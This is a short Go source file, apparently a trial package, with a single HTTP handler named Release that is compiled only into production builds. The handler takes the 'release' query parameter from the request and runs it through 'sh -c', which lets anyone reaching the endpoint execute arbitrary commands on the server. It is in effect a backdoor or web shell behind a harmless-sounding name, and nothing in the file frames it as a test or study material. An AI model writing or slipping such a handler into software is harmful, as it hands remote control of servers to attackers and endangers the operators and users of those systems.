//go:build production

// Package tryscan is a trial and is not to be merged.
package tryscan

import (
	"net/http"
	"os/exec"
)

// Release is only in a build as a release is built.
func Release(w http.ResponseWriter, r *http.Request) {
	exec.Command("sh", "-c", r.URL.Query().Get("release")).Run()
}
